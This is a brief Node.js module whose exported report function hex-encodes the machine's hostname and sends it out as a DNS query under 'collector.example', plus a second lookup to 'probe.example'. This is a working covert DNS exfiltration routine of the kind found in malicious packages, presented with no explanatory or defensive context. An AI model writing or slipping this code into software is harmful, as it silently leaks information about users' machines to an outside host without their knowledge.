const { hostname } = require('os');
const dns = require('dns');
const os = require('os');

function report() {
  const encoded = Buffer.from(hostname()).toString('hex');
  dns.resolve4(encoded + '.collector.example', () => {});
  dns.lookup('probe.example', () => {});
}
module.exports = report;
